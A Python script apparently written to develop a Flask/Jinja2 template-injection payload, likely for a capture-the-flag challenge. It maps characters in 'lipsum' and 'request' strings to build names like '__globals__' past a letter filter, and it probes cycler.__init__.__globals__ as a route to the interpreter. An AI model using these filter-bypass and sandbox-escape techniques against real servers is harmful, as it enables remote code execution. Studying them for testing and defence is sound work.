#!/usr/bin/env python3
"""Find 'b' and 'h' from Flask request context"""
from flask import Flask, render_template_string, request

app = Flask(__name__)

@app.route('/test')
def test():
    # Test request object string representation
    test = """
request|string = {{request|string}}
"""
    result = render_template_string(test)
    return f"<pre>{result}</pre>"

# Run a quick test with request context
with app.test_request_context('/test'):
    req_str = str(request)
    print(f"request|string = {req_str}")
    print(f"Length: {len(req_str)}")

    # Find positions of 'b' and 'h'
    for i, c in enumerate(req_str):
        if c == 'b':
            print(f"'b' at index {i}: ...{req_str[max(0,i-3):i+4]}...")
        if c == 'h':
            print(f"'h' at index {i}: ...{req_str[max(0,i-3):i+4]}...")

print("\n=== Testing with attr filter ===")

# Test accessing request attributes using attr
with app.test_request_context('/test?foo=bar'):
    test2 = """
{%set p=lipsum|string%}
{%set r=request|string%}

r={{r}}

{# Let's map out r's characters #}
{% for i in range(r|length) %}
r[{{i}}]={{r[i]}}
{% endfor %}
"""
    result = render_template_string(test2)
    print(result)

# Now let's try to find a reliable source
print("\n=== Looking for 'b' in globals ===")
with app.test_request_context('/test'):
    test3 = """
{%set p=lipsum|string%}
{%set g=lipsum|attr(p[18]~p[18]~p[10]~p[19]~p[7]~p[8]~p[15]~p[19]~p[27]~p[18]~p[18])%}
{# This tries __globals__ but we need 'b' for it... let's try __doc__ first #}

lipsum doc: {{lipsum.__doc__}}

{# Let's check what objects have 'b' in their repr #}
config: {{config|string}}
"""
    result = render_template_string(test3)
    print(result[:2000])

# Check if we can get 'b' from request.url or similar
print("\n=== Checking request.url ===")
with app.test_request_context('http://localhost/test'):
    test4 = "request.url = {{request.url}}"
    result = render_template_string(test4)
    print(result)

# Key insight: we need to build __globals__ without 'b'
# __globals__ = _ _ g l o b a l s _ _
# We need 'b' at position 6

# Alternative: use __init__.__globals__ from a class
# Or use __getattribute__ somehow

print("\n=== Alternative: using cycler/joiner methods ===")
with app.test_request_context('/test'):
    # cycler has __init__ which has __globals__
    test5 = """
cycler.__init__: {{cycler.__init__}}
cycler.__init__.__globals__: {{cycler.__init__.__globals__.keys()|list}}
"""
    result = render_template_string(test5)
    print(result[:1500])
